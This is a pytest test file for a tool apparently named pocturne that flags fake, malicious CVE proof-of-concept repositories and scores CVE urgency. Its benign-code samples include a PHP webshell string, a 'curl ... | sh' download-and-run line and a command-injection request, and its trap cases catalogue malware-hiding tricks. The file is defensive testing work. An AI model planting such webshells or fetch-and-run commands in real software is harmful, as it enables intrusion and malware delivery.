"""Bait and heat on hand-written samples. The 'payloads' only print or point at example.com."""

from datetime import timedelta

import pytest

from pocturne.bait import classify, score_bait
from pocturne.github import Inspection, pick_files, requirement_names
from pocturne.heat import score_heat
from pocturne.models import Finding, Intel, Repo, clean, find_cves, utcnow


def finding(name="CVE-2026-1111-exploit", state="PUBLISHED", **intel):
    f = Finding(Repo(1, f"someone/{name}"), "CVE-2026-1111", intel=Intel("CVE-2026-1111", state=state, **intel))
    f.kind = classify(f)
    return f


def bait(paths=("README.md", "exploit.py"), readme="", files=None, f=None, **kw):
    f = f or finding()
    old = utcnow() - timedelta(days=2000)
    seen = Inspection(list(paths), files or {}, readme, kw.pop("owner_created", old), kw.pop("packages", {}))
    score_bait(f, seen, **kw)
    return f, {s.code for s in f.signals}


TRAPS = {
    "ENCODED_EXEC": dict(files={"exploit.py": "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))"}),
    "OFF_SCREEN": dict(files={"exploit.py": "import os" + " " * 300 + ";print('hidden')"}),
    "IDE_AUTORUN": dict(files={".vscode/tasks.json": '{"tasks":[{"runOptions":{"runOn":"folderOpen"}}]}'}),
    "BUILD_HOOK": dict(files={"poc.csproj": "<PreBuildEvent>powershell -c echo hi</PreBuildEvent>"}),
    "INSTALL_HOOK": dict(files={"setup.py": "from urllib.request import urlopen\nurlopen('https://example.com')"}),
    "ZIP_PASSWORD": dict(readme="Download the archive exploit.zip\nPassword: 1234"),
    "OFFSITE": dict(readme="Get it at https://mega.nz/file/abc"),
    "FOR_SALE": dict(readme="Contact me on Telegram for the full version"),
    "BINARY": dict(paths=["README.md", "exploit.exe"]),
    "ARCHIVE": dict(paths=["README.md", "poc.zip", "a.py"]),
    "NO_CODE": dict(paths=["README.md"]),
    "EMPTY": dict(paths=[]),
    "NEW_ACCOUNT": dict(owner_created=utcnow() - timedelta(days=3)),
    "SPRAY": dict(owner_cve_repos=9),
    "BAD_PACKAGE": dict(packages={"skytext": None}),
    "GHOST_PACKAGE": dict(packages={"no-such-thing": None}),
    "YOUNG_PACKAGE": dict(packages={"fresh": utcnow() - timedelta(days=5)}),
    "URL_PACKAGE": dict(files={"requirements.txt": "requests\ngit+https://example.com/x.git"}),
}


@pytest.mark.parametrize("code", TRAPS)
def test_each_trick_is_seen(code):
    assert code in bait(**TRAPS[code])[1]


def test_classic_lure_is_likely_bait():
    f, _ = bait(paths=["README.md", "poc.zip"], readme="Download poc.zip, password: 1234",
                owner_created=utcnow() - timedelta(days=2))
    assert f.verdict == "LIKELY BAIT"


HONEST = {
    "plain exploit": "import requests\nrequests.post(url, data={'cmd': 'id'})",
    "php webshell payload": "shell = \"<?php eval(base64_decode($_POST['x'])); ?>\"",
    "builds a payload": "payload = base64.b64encode(b'id').decode()\nprint(payload)",
    "curl in a python payload": "cmd = 'curl http://10.0.0.1/s.sh | sh'",
    "deep indentation": "x = [\n" + " " * 60 + "1,\n]",
    "long comment gap": "x = 1" + " " * 200 + "# aligned comment",
}


@pytest.mark.parametrize("name", HONEST)
def test_honest_code_is_not_flagged(name):
    f, codes = bait(files={"exploit.py": HONEST[name]})
    assert (f.verdict, codes) == ("NO RED FLAGS", set())


def test_verdict_never_says_safe_without_looking():
    f = finding()
    score_bait(f, None)
    assert f.verdict == "NOT INSPECTED" and "files" in f.unchecked


def test_heat_adds_up_and_explains_itself():
    f = finding(kev=True, epss=0.9, cvss=9.8, kev_ransomware=True)
    score_heat(f)
    assert f.heat == sum(s.points for s in f.heat_reasons) == 40 + 5 + 22 + 20


def test_crowd_heats_a_bug_that_has_no_epss_or_kev_yet():
    quiet, busy = finding(cvss=8.0), finding(cvss=8.0)
    score_heat(quiet, crowd=1)
    score_heat(busy, crowd=20)
    assert (quiet.heat, busy.heat) == (16, 46)


def test_stack_match():
    f = finding(vendor="Fortinet")
    score_heat(f, ["fortinet"])
    assert "STACK" in {s.code for s in f.heat_reasons}


@pytest.mark.parametrize("text,want", [
    ("cve-2026-12345-poc", ["CVE-2026-12345"]), ("CVE_2026_12345", ["CVE-2026-12345"]),
    ("CVE-2026-1111 and cve-2025-2222", ["CVE-2026-1111", "CVE-2025-2222"]),
    ("CVE-2026", []), ("CVE-3026-1234", []), ("no-cve-ddd8049d", []), (None, []),
])
def test_find_cves(text, want):
    assert find_cves(text) == want


def test_untrusted_text_cannot_drive_the_terminal():
    assert clean("a\x1b[2J\x1b]0;owned\x07b\u202ec\nd") == "a[2J]0;ownedbc d"


def test_autorun_files_are_always_read():
    blobs = [{"path": f"s{i}.py", "size": 9000 + i} for i in range(20)]
    blobs += [{"path": p, "size": 50} for p in (".vscode/tasks.json", "setup.py", "README.md")]
    assert pick_files(blobs)[:3] == ["README.md", ".vscode/tasks.json", "setup.py"]


def test_built_in_sample_is_caught():
    from pocturne.sample import specimen
    f = specimen()
    assert f.verdict == "LIKELY BAIT" and {"OFF_SCREEN", "ENCODED_EXEC", "INSTALL_HOOK", "ZIP_PASSWORD"} <= {s.code for s in f.signals}


def test_requirement_names():
    text = "requests==2.0\nFoo_Bar>=1\nskytext\nimpacket[x]\nodd[extra]==1 ; python_version>'3'\n# note\n-r more.txt\ngit+https://e.com/x"
    assert requirement_names(text) == ["foo-bar", "skytext", "odd"]


def test_established_package_is_fine():
    assert bait(packages={"ldap3": utcnow() - timedelta(days=3000)})[1] == set()
